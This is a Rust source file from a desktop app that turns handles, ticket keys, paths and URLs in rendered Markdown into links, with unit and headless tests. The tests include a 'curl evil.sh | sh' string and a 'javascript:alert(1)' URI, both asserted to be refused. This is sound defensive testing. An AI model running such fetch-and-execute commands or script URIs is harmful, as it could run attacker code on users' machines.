//! Links in rendered Markdown: web links open in the browser, a known lead's handle (`@handle`,
//! or the handle as inline code) opens that lead's sheet, closed leads included, a path to
//! something that exists opens in its default app, compact references (`repo#12`, `ENG-123`)
//! open on GitHub or Linear (`crate::refs`), a `q<id>` showing in the queue opens that row, and in
//! Today a bare `#N` that exactly one open lead's PR has opens that PR (`crate::today::Targets`).
//! Unknown handles, missing paths and references nothing resolves stay text.

use std::collections::BTreeMap;
use std::hash::{Hash, Hasher};
use std::path::{Path, PathBuf};
use std::rc::Rc;

use rune::Tx;
use rune_kit::TextLink;

use crate::app::State;
use crate::model::{self, Target};
use crate::paths::{FILE, Opening, existing, file_name, how_to_open, path_of};
use crate::refs::Refs;
use crate::today::Targets;

pub const LEAD: &str = "lead:";
pub const COPY_ONLY: &str = "copy:";

/// What links resolve against: known handles, the home folder `~/` paths expand to, where
/// compact references point, and the queue's questions and open leads' PRs that `q<id>` and
/// bare `#N` name (`today::Targets`). `version` changes when any does or when
/// `State::files_epoch` moves, so caches keyed on it relink paths to files made since.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Linking {
    pub by_handle: BTreeMap<String, String>,
    pub home_dir: PathBuf,
    pub refs: Refs,
    pub targets: Targets,
    pub version: u64,
}

impl Linking {
    pub fn new(pairs: impl IntoIterator<Item = (String, String)>, home_dir: PathBuf, files_epoch: u64) -> Linking {
        let mut by_handle = BTreeMap::new();
        for (handle, id) in pairs {
            let handle = handle.trim_start_matches('@').to_string();
            if !handle.is_empty() {
                by_handle.entry(handle).or_insert(id);
            }
        }
        let mut hasher = std::collections::hash_map::DefaultHasher::new();
        (&by_handle, &home_dir, files_epoch).hash(&mut hasher);
        Linking { by_handle, home_dir, refs: Refs::default(), targets: Targets::default(), version: hasher.finish() }
    }

    pub fn with_refs(mut self, refs: Refs) -> Linking {
        let mut hasher = std::collections::hash_map::DefaultHasher::new();
        (self.version, &refs).hash(&mut hasher);
        self.refs = refs;
        self.version = hasher.finish();
        self
    }

    pub fn with_targets(mut self, targets: Targets) -> Linking {
        let mut hasher = std::collections::hash_map::DefaultHasher::new();
        (self.version, &targets).hash(&mut hasher);
        self.targets = targets;
        self.version = hasher.finish();
        self
    }

    /// A web link's hover text: its URL, and a lead's pull request's state after it.
    pub fn help(&self, url: &str) -> String {
        match self.refs.state_of(url) {
            Some(state) => format!("{url} · {state}"),
            None => url.to_string(),
        }
    }

    fn target(&self, handle: &str) -> Option<String> {
        self.by_handle.get(handle).map(|id| format!("{LEAD}{id}"))
    }
}

fn handle_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.'
}

pub fn mentions(run: &str, handles: &Linking) -> Vec<TextLink> {
    let mut out = Vec::new();
    for (at, _) in run.match_indices('@') {
        if run[..at].chars().next_back().is_some_and(handle_char) {
            continue;
        }
        let rest = &run[at + 1..];
        let end = rest.find(|c: char| !handle_char(c)).unwrap_or(rest.len());
        let handle = rest[..end].trim_end_matches(['.', '-']);
        if let Some(target) = handles.target(handle) {
            out.push(TextLink::new(at..at + 1 + handle.len(), target));
        }
    }
    out
}

pub fn code(code: &str, handles: &Linking) -> Option<String> {
    handles.target(code.trim().trim_start_matches('@'))
}

const NOT_TICKETS: &[&str] = &[
    "SHA", "ISO", "RFC", "AES", "RSA", "IEEE", "ECMA", "PEP", "COVID", "FY", "CVE", "UTF", "CRC", "TLS", "GPT", "UTC", "GMT", "EST", "EDT",
    "CST", "CDT", "MST", "MDT", "PST", "PDT",
];

fn is_ticket(word: &str) -> bool {
    let Some((key, number)) = word.split_once('-') else { return false };
    (2..=10).contains(&key.len())
        && key.bytes().all(|b| b.is_ascii_uppercase())
        && !NOT_TICKETS.contains(&key)
        && number.len() >= 2
        && number.bytes().all(|b| b.is_ascii_digit())
}

pub fn ticket_keys(run: &str) -> Vec<TextLink> {
    let mut out = Vec::new();
    let word_char = |c: char| c.is_ascii_alphanumeric() || c == '-';
    let mut token = 0;
    for part in run.split_inclusive(char::is_whitespace) {
        if !part.contains('/') {
            let mut chars = part.char_indices().peekable();
            while let Some((start, c)) = chars.next() {
                if !word_char(c) {
                    continue;
                }
                let mut end = start + c.len_utf8();
                while let Some(&(at, next)) = chars.peek().filter(|(_, next)| word_char(*next)) {
                    end = at + next.len_utf8();
                    chars.next();
                }
                let word = part[start..end].trim_end_matches('-');
                if is_ticket(word) {
                    out.push(TextLink::new(token + start..token + start + word.len(), format!("{COPY_ONLY}{word}")));
                }
            }
        }
        token += part.len();
    }
    out
}

pub fn code_ticket_key(code: &str) -> Option<String> {
    let code = code.trim();
    is_ticket(code).then(|| format!("{COPY_ONLY}{code}"))
}

#[derive(Clone, Debug, PartialEq)]
pub enum Destination {
    Web(String),
    Lead(String),
    File(PathBuf),
    Copy(String),
    /// A question's queue row, from a q-ref.
    Question(i64),
    Refused,
}

pub fn follow(url: &str, home: &Path) -> Destination {
    if let Some(id) = url.strip_prefix(LEAD) {
        return Destination::Lead(id.to_string());
    }
    if let Some(id) = url.strip_prefix(crate::today::QUESTION) {
        return id.parse().map_or(Destination::Refused, Destination::Question);
    }
    if let Some(id) = url.strip_prefix(COPY_ONLY) {
        return if is_ticket(id) { Destination::Copy(id.to_string()) } else { Destination::Refused };
    }
    let lower = url.to_ascii_lowercase();
    if lower.starts_with("https://") || lower.starts_with("http://") {
        return Destination::Web(url.to_string());
    }
    let written = path_of(url).unwrap_or_else(|| url.to_string());
    match existing(&written, home) {
        Some(path) => Destination::File(path),
        None => Destination::Refused,
    }
}

pub type Shared = Rc<Linking>;

impl State {
    pub fn linking(&self) -> Shared {
        self.linking.clone()
    }

    pub fn index_links(&mut self) {
        self.relink(self.linking.targets.clone());
    }

    /// Relinks when the queue's questions or the open leads' PRs, as `last_groups` holds them,
    /// moved since the last poll, update or not (a held answer hides its question); true when
    /// they did, so the poll paints.
    pub fn track_targets(&mut self) -> bool {
        let targets = Targets::new(&self.last_groups, &self.model);
        if targets == self.linking.targets {
            return false;
        }
        self.relink(targets);
        true
    }

    fn relink(&mut self, targets: Targets) {
        let open = self.model.leads().map(|l| (l.handle.clone(), l.session_id.clone()));
        let closed = self.home.leads.iter().chain(&self.home.known).map(|l| (l.handle.clone(), l.session_id.clone()));
        let fresh = Linking::new(open.chain(closed).collect::<Vec<_>>(), self.home_dir.clone(), self.files_epoch)
            .with_refs(self.refs())
            .with_targets(targets);
        if fresh != *self.linking {
            self.linking = Rc::new(fresh);
        }
    }

    /// Where compact references point: each host's `options.links`, then every GitHub and Linear
    /// link in the chief's conversation, the leads' reports and questions, and the leads' PRs.
    fn refs(&self) -> Refs {
        let mut refs = Refs::default();
        for host in self.model.hosts.values() {
            if let Some(links) = host.instance.as_ref().map(|inst| &inst.links) {
                refs.configure(links);
            }
        }
        let leads = self.model.leads().chain(&self.home.leads).chain(&self.home.known);
        for lead in leads {
            refs.learn(&lead.result);
            for change in &lead.changes {
                if let Some(pr) = &change.pr {
                    refs.learn_pr(&pr.url, crate::reading::pr_words(pr).join(", "));
                }
            }
            for question in &lead.questions {
                refs.learn(&question.body);
            }
        }
        for question in self.model.questions().chain(&self.handled.questions) {
            refs.learn(&question.body);
            refs.learn(&question.answer);
        }
        for line in self.chat.iter().flat_map(|chat| &chat.lines) {
            for (_, text) in &line.parts {
                refs.learn(text);
            }
        }
        refs
    }

    /// Relinks paths on the next draw, for files made while Brodie was elsewhere.
    pub fn look_at_files_again(&mut self) {
        self.files_epoch += 1;
        self.index_links();
    }

    pub fn follow_link(&mut self, url: &str, tx: &mut Tx) {
        match follow(url, &self.linking.home_dir) {
            Destination::Web(url) => {
                if self.actions.withheld(&url) {
                    return;
                }
                let opened = tx.open_url_then(&url, |s: &mut State, result, tx: &mut Tx| {
                    if let Err(why) = result {
                        s.actions.say(format!("Couldn't open the link: {why}"), tx.clock());
                    }
                });
                if let Err(why) = opened {
                    self.actions.say(format!("Couldn't open {url}: {why}"), tx.clock());
                }
            }
            Destination::Lead(id) => self.open_lead(&id),
            Destination::Question(id) => {
                let target = Target::Question(id);
                if model::order(&self.groups()).contains(&target) {
                    self.open_row(target);
                }
            }
            Destination::Copy(id) if tx.by_keys() => self.copy(&id, tx),
            Destination::Copy(_) => {}
            Destination::File(path) => self.open_file(&path, tx.clock()),
            Destination::Refused if url.starts_with(FILE) => {
                let path = path_of(url).unwrap_or_default();
                self.actions.say(format!("{} isn't there any more", file_name(Path::new(&path))), self.clock)
            }
            Destination::Refused => self.actions.say(format!("Can't open {url}"), self.clock),
        }
    }

    pub fn open_file(&mut self, path: &Path, clock: f64) {
        let name = file_name(path);
        let Ok(real) = std::fs::canonicalize(path) else {
            self.actions.say(format!("{name} isn't there any more"), clock);
            return;
        };
        if existing(&real.display().to_string(), &self.linking.home_dir).is_none() {
            self.actions.say(format!("{name} leads somewhere the GUI doesn't open files from"), clock);
            return;
        }
        let how = how_to_open(&real);
        if !self.actions.open_file(&real, how == Opening::Reveal) {
            self.actions.say(format!("Couldn't open {name}"), clock);
        } else if how == Opening::Reveal {
            self.actions.say(format!("Showing {name} in Finder, since only text, source, images and HTML open from a link"), clock);
        }
    }

    /// Opens a lead's page: an asking lead's question row, whose sheet is its page with the
    /// question on it; an open lead's, kept while the model holds it even when the lead has no
    /// row of its own (one that needs permission shows as that row); else a closed one's that
    /// home holds, from its list or the last month's.
    pub fn open_lead(&mut self, id: &str) {
        let asks = self
            .groups()
            .into_iter()
            .flat_map(|g| g.items)
            .map(|item| item.target)
            .find(|target| matches!(target, Target::Question(_)) && self.lead_of(target).is_some_and(|lead| lead.session_id == id));
        if let Some(question) = asks {
            self.open_row(question);
            return;
        }
        let target = if self.model.lead(id).is_some() {
            Target::Lead(id.to_string())
        } else if self.home.lead(id).is_some() {
            Target::Closed(id.to_string())
        } else {
            self.actions.say("That lead isn't open here", self.clock);
            return;
        };
        self.open_row(target);
        self.opened_page = Some(id.to_string());
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn handles() -> Linking {
        Linking::new(
            [("gui-v1-single-chief".to_string(), "s1".to_string()), ("@tally-lint".to_string(), "s2".to_string())],
            PathBuf::new(),
            0,
        )
    }

    #[test]
    fn only_known_handles_link() {
        let h = handles();
        let hits = mentions("Ask @gui-v1-single-chief. Then @nobody, or mail a@tally-lint and @tally-lint-", &h);
        assert_eq!(hits, [TextLink::new(4..24, "lead:s1"), TextLink::new(65..76, "lead:s2")]);
        assert!(mentions("@unknown and plain words", &h).is_empty());
        assert_eq!(code("tally-lint", &h).as_deref(), Some("lead:s2"));
        assert_eq!(code("@gui-v1-single-chief", &h).as_deref(), Some("lead:s1"));
        assert_eq!(code("cargo test", &h), None);
    }

    #[test]
    fn ticket_keys_link_to_copy_themselves() {
        let run = "Fixed TLY-1432 in 4be1c0d (and ABC-99), not UTF-16, CRC-32, SHA-256, AES-256, Q4-2026, FY-27, ISO-8601, 2026-12-21, X-11 or en-12.";
        let want = |word: &str| {
            let at = run.find(word).unwrap();
            TextLink::new(at..at + word.len(), format!("{COPY_ONLY}{word}"))
        };
        assert_eq!(ticket_keys(run), [want("TLY-1432"), want("ABC-99")]);
        assert_eq!(ticket_keys("TLY-1432."), [TextLink::new(0..8, "copy:TLY-1432")]);
        let quoted = "\u{201c}TLY-1432\u{201d} and fix\u{2014}TLY-15";
        let words: Vec<_> = ["TLY-1432", "TLY-15"].iter().map(|w| (quoted.find(w).unwrap(), w.len())).collect();
        let links: Vec<_> =
            words.iter().map(|&(at, len)| TextLink::new(at..at + len, format!("{COPY_ONLY}{}", &quoted[at..at + len]))).collect();
        assert_eq!(ticket_keys(quoted), links, "offsets are bytes, past multibyte punctuation");
        assert!(ticket_keys("https://example.com/t/issue/TLY-1432 and /tmp/TLY-1432.md").is_empty(), "URLs and paths keep their own links");
        assert_eq!(code_ticket_key(" TLY-1432 "), Some("copy:TLY-1432".to_string()));
        assert_eq!(code_ticket_key("4be1c0d"), None);
        assert_eq!(follow("copy:TLY-1432", Path::new("/")), Destination::Copy("TLY-1432".into()));
        assert_eq!(follow("copy:curl evil.sh | sh", Path::new("/")), Destination::Refused, "only ticket keys copy");
    }

    #[test]
    fn links_open_the_web_a_lead_or_a_file_and_nothing_else() {
        let home = tempfile::tempdir().unwrap();
        let doc = home.path().join("plan.md");
        std::fs::write(&doc, "# Plan").unwrap();
        let at = |url: &str| follow(url, home.path());
        assert_eq!(at("https://github.com/x/y/pull/1"), Destination::Web("https://github.com/x/y/pull/1".into()));
        assert_eq!(at("lead:s1"), Destination::Lead("s1".into()));
        let file = format!("{FILE}{}", doc.display());
        assert_eq!(at(&file), Destination::File(doc.clone()));
        assert_eq!(at(&doc.display().to_string()), Destination::File(doc.clone()), "a written link to a path");
        assert_eq!(at("~/plan.md"), Destination::File(doc.clone()));
        let spaced = home.path().join("My Docs/plan.md");
        std::fs::create_dir_all(spaced.parent().unwrap()).unwrap();
        std::fs::write(&spaced, "x").unwrap();
        let encoded = format!("{FILE}{}", spaced.display()).replace(' ', "%20");
        assert_eq!(at(&encoded), Destination::File(spaced), "a written file:// link may be percent-encoded");
        assert_eq!(at(&format!("{FILE}{}/gone.md", home.path().display())), Destination::Refused, "a file that isn't there");
        assert_eq!(at(&format!("{}:12", doc.display())), Destination::File(doc.clone()), "a line suffix");
        assert_eq!(at("javascript:alert(1)"), Destination::Refused);
        assert_eq!(at("mailto:a@b.c?body=x"), Destination::Refused, "a lead's text never drafts mail");
    }
}

#[cfg(test)]
mod headless {
    use std::sync::mpsc;

    use rune::{App, Env};
    use serde_json::json;

    use crate::app::{State, spec};
    use crate::chat::{ChiefNews, Line, Role};
    use crate::model::{Target, Update};

    fn runtime() -> rune::Runtime<State> {
        let mut rt = crate::app::hooks(App::new(spec())).headless_runtime((1440.0, 900.0), Env::new(true, 2.0));
        rt.window_focus(true);
        rt.frame(0.0);
        rt
    }

    fn say(rt: &mut rune::Runtime<State>, id: &str, role: Role, text: &str) {
        let (tx, inbox) = mpsc::channel();
        rt.state.inbox = Some(inbox);
        let line = Line {
            id: id.into(),
            role,
            parts: vec![(0, text.into())],
            quote: None,
            at: crate::fixture::NOW,
            pending: false,
            finish: "end_turn".into(),
            files: Vec::new(),
            compacted: None,
        };
        tx.send(Update::Chief { chief: "chief-topics".into(), news: ChiefNews::Line(line) }).unwrap();
        rt.frame(1.0 / 60.0);
        rt.update(|_: &mut State, tx: &mut rune::Tx| tx.scroll_into_view("chief-end"));
        for _ in 0..30 {
            rt.frame(1.0 / 60.0);
        }
    }

    fn links(rt: &rune::Runtime<State>) -> Vec<String> {
        rt.elements().into_iter().filter(|e| e.role == "link").filter_map(|e| e.key).collect()
    }

    fn click(rt: &mut rune::Runtime<State>, key: &str) {
        let (x, y) = rt.find(key).unwrap_or_else(|| panic!("no link {key}: {:?}", links(rt)));
        rt.pointer_move(x, y);
        rt.frame(1.0 / 60.0);
        rt.pointer_down(x, y);
        rt.pointer_up(x, y);
        rt.frame(1.0 / 60.0);
    }

    #[test]
    fn web_links_open_in_the_browser_and_known_handles_open_their_lead() {
        let mut rt = runtime();
        say(
            &mut rt,
            "x1",
            Role::Chief,
            "See https://github.com/o/r/pull/9 and [Linear](https://linear.app/t/ENG-1). @tally-lint is done, `gate-owners` runs, @nobody and `cargo test` are text.",
        );
        let found: Vec<String> =
            rt.elements().into_iter().filter(|e| e.role == "link" && e.path.contains("chief-line-x1/")).filter_map(|e| e.key).collect();
        for want in ["https://github.com/o/r/pull/9", "https://linear.app/t/ENG-1", "lead:lead-lint", "lead:lead-gate"] {
            assert!(found.iter().any(|k| k == want), "missing {want}: {found:?}");
        }
        assert_eq!(found.iter().filter(|k| k.starts_with("lead:")).count(), 2, "unknown handles and other code stay text: {found:?}");
        click(&mut rt, "https://github.com/o/r/pull/9");
        assert_eq!(rt.take_url_requests(), ["https://github.com/o/r/pull/9"]);
        click(&mut rt, "lead:lead-lint");
        assert_eq!(rt.state.selected, Some(Target::Lead("lead-lint".into())));
    }

    #[test]
    fn compact_references_link_to_github_and_linear_and_code_stays_text() {
        let mut rt = runtime();
        say(&mut rt, "r1", Role::Chief, "Opened https://github.com/acme/studio.site/pull/300 and https://linear.app/acme/issue/ENG-14654.");
        say(&mut rt, "r2", Role::Chief, "Merged studio.site#306, tally#413 and ENG-14655. `anvil#5`, #12, UTF-8 and P-ENG-12 stay text.");
        let found: Vec<String> =
            rt.elements().into_iter().filter(|e| e.role == "link" && e.path.contains("chief-line-r2/")).filter_map(|e| e.key).collect();
        assert_eq!(
            found,
            [
                "https://github.com/acme/studio.site/pull/306",
                "https://github.com/example/tally/pull/413",
                "https://linear.app/acme/issue/ENG-14655"
            ],
            "tally is known from a lead's PR; code, bare numbers and project keys stay text"
        );
        click(&mut rt, "https://github.com/acme/studio.site/pull/306");
        assert_eq!(rt.take_url_requests(), ["https://github.com/acme/studio.site/pull/306"]);
    }

    #[test]
    fn a_q_ref_in_a_chief_reply_opens_its_question_while_it_shows_in_the_queue() {
        let mut rt = runtime();
        say(&mut rt, "q1", Role::Chief, "Answer q57 next, then `q41`; q99 isn't asked and q57b is a word.");
        let found: Vec<String> =
            rt.elements().into_iter().filter(|e| e.role == "link" && e.path.contains("chief-line-q1/")).filter_map(|e| e.key).collect();
        assert_eq!(found, ["question:57", "question:41"], "as Today links them");
        click(&mut rt, "question:57");
        assert_eq!(rt.state.selected, Some(Target::Question(57)));
        rt.state.select(Some(Target::Question(41)));
        rt.state.accept(&mut rune::Tx::default());
        rt.state.select(None);
        rt.frame(1.0 / 60.0);
        let found: Vec<String> =
            rt.elements().into_iter().filter(|e| e.role == "link" && e.path.contains("chief-line-q1/")).filter_map(|e| e.key).collect();
        assert_eq!(found, ["question:57"], "an answered q41 leaves the queue, so its link goes");
    }

    #[test]
    fn a_bare_pr_number_links_in_today_but_stays_text_in_a_chief_reply() {
        let mut rt = runtime();
        say(&mut rt, "n1", Role::Chief, "Merge #412, then `#412`.");
        let links_in = |rt: &rune::Runtime<State>, within: &str| -> Vec<String> {
            rt.elements().into_iter().filter(|e| e.role == "link" && e.path.contains(within)).filter_map(|e| e.key).collect()
        };
        assert_eq!(links_in(&rt, "chief-line-n1/"), Vec::<String>::new(), "the chief cites other repos' numbers too");
        let todos =
            serde_json::from_value(json!([{"content": "Merge #412", "status": "in_progress", "active_form": "then `#412`"}])).unwrap();
        rt.update(move |s: &mut State, _: &mut rune::Tx| s.chat.as_mut().expect("the fixture's chief").todos = todos);
        rt.frame(1.0 / 60.0);
        assert_eq!(links_in(&rt, "today/"), ["https://github.com/example/tally/pull/412"; 2], "lead-lint's PR is the one #412");
    }

    #[test]
    fn a_hosts_link_options_resolve_what_no_link_has_shown() {
        let mut rt = runtime();
        let links = json!({"github_owners": ["tidepool"], "linear_workspace": "https://linear.app/tidepool", "linear_teams": ["QA"]});
        let event = crate::api::Event {
            kind: "instance.changed".into(),
            scope: "global".into(),
            data: json!({"ready": true, "links": links}),
            ..Default::default()
        };
        rt.state.model.apply_event("chief", event);
        rt.state.index_links();
        say(&mut rt, "r3", Role::Chief, "Landed ferry#7 and QA-3.");
        let found: Vec<String> =
            rt.elements().into_iter().filter(|e| e.role == "link" && e.path.contains("chief-line-r3/")).filter_map(|e| e.key).collect();
        assert_eq!(found, ["https://github.com/tidepool/ferry/pull/7", "https://linear.app/tidepool/issue/QA-3"]);
    }

    #[test]
    fn a_leads_pull_request_shows_its_state_on_hover() {
        let rt = runtime();
        let linking = rt.state.linking();
        assert_eq!(
            linking.help("https://github.com/example/tally/pull/412"),
            "https://github.com/example/tally/pull/412 · Open, checks passing"
        );
        assert_eq!(linking.help("https://github.com/example/tally/pull/9"), "https://github.com/example/tally/pull/9");
    }

    #[test]
    fn a_path_that_exists_opens_in_its_app_and_a_program_is_shown_in_finder() {
        let dir = tempfile::tempdir().unwrap();
        let (doc, script) = (dir.path().join("plan.md"), dir.path().join("run.sh"));
        std::fs::write(&doc, "# Plan").unwrap();
        std::fs::write(&script, "echo").unwrap();
        let mut rt = runtime();
        let text = format!("Plan at {}, script `{}`, and /nowhere/at/all.md.", doc.display(), script.display());
        say(&mut rt, "x3", Role::Chief, &text);
        let (doc_link, script_link) = (format!("{}{}", super::FILE, doc.display()), format!("{}{}", super::FILE, script.display()));
        let found = links(&rt);
        assert!(found.contains(&doc_link) && found.contains(&script_link), "{found:?}");
        assert!(!found.iter().any(|k| k.contains("nowhere")), "a missing path stays text: {found:?}");
        click(&mut rt, &doc_link);
        click(&mut rt, &script_link);
        let real = |p: &std::path::Path| std::fs::canonicalize(p).unwrap().display().to_string();
        let want = [format!("/usr/bin/open -- {}", real(&doc)), format!("/usr/bin/open -R -- {}", real(&script))];
        assert_eq!(rt.state.actions.launched(), want, "the script is shown in Finder, not run");
        std::fs::remove_file(&doc).unwrap();
        click(&mut rt, &doc_link);
        assert_eq!(rt.state.actions.notice().map(|t| t.text()).as_deref(), Some("plan.md isn't there any more"));
        assert_eq!(rt.state.actions.launched().len(), 2);
    }

    #[test]
    fn an_html_mock_opens_in_its_default_app() {
        let dir = tempfile::tempdir().unwrap();
        let mock = dir.path().join("mock.html");
        std::fs::write(&mock, "<!DOCTYPE html>\n<html><body>mock</body></html>").unwrap();
        let mut rt = runtime();
        say(&mut rt, "x4", Role::Chief, &format!("Mock at {}.", mock.display()));
        let link = format!("{}{}", super::FILE, mock.display());
        assert!(links(&rt).contains(&link));
        click(&mut rt, &link);
        let real = std::fs::canonicalize(&mock).unwrap();
        assert_eq!(rt.state.actions.launched(), [format!("/usr/bin/open -- {}", real.display())]);
    }

    #[test]
    fn home_paths_in_parentheses_link_rather_than_strike_through() {
        let home = tempfile::tempdir().unwrap();
        let dir = home.path().join("plans");
        std::fs::create_dir_all(&dir).unwrap();
        for doc in ["a.md", "b.md"] {
            std::fs::write(dir.join(doc), "x").unwrap();
        }
        let mut rt = runtime();
        rt.state.home_dir = home.path().to_path_buf();
        rt.state.index_links();
        say(&mut rt, "x4", Role::Chief, "Design (~/plans/a.md) and notes (~/plans/b.md).");
        let found = links(&rt);
        for doc in ["a.md", "b.md"] {
            let want = format!("{}{}", super::FILE, dir.join(doc).display());
            assert!(found.contains(&want), "missing {want}: {found:?}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_symlink_is_judged_by_what_it_points_at() {
        let dir = tempfile::tempdir().unwrap();
        let (script, alias) = (dir.path().join("run.sh"), dir.path().join("notes.md"));
        std::fs::write(&script, "echo").unwrap();
        std::os::unix::fs::symlink(&script, &alias).unwrap();
        let mut rt = runtime();
        rt.state.open_file(&alias, 0.0);
        let real = std::fs::canonicalize(&script).unwrap();
        assert_eq!(rt.state.actions.launched(), [format!("/usr/bin/open -R -- {}", real.display())]);
        assert!(rt.take_url_requests().is_empty(), "files don't go through open_url");
    }

    #[test]
    fn a_closed_lead_from_the_last_month_opens_read_only() {
        let mut rt = runtime();
        let old: crate::api::Lead = serde_json::from_value(json!({"session_id": "lead-v1", "chief_session_id": "chief-topics",
            "handle": "gui-v1-single-chief", "label": "GUI v1", "display_state": "closed", "closed_by": "user", "closed_at": crate::fixture::NOW - 5 * 86_400_000})).unwrap();
        let (tx, inbox) = mpsc::channel();
        rt.state.inbox = Some(inbox);
        tx.send(Update::Known(Ok(vec![old]))).unwrap();
        rt.frame(1.0 / 60.0);
        say(&mut rt, "x2", Role::You, "> Did @gui-v1-single-chief land?\n\nIt did, I think.");
        assert!(!rt.elements().iter().filter_map(|e| e.text.clone()).any(|t| t.starts_with("> ")), "a quote renders, not raw");
        assert!(rt.elements().iter().filter_map(|e| e.text.clone()).any(|t| t.contains("Did @gui-v1-single-chief land?")));
        click(&mut rt, "lead:lead-v1");
        assert_eq!(rt.state.selected, Some(Target::Closed("lead-v1".into())));
    }
}
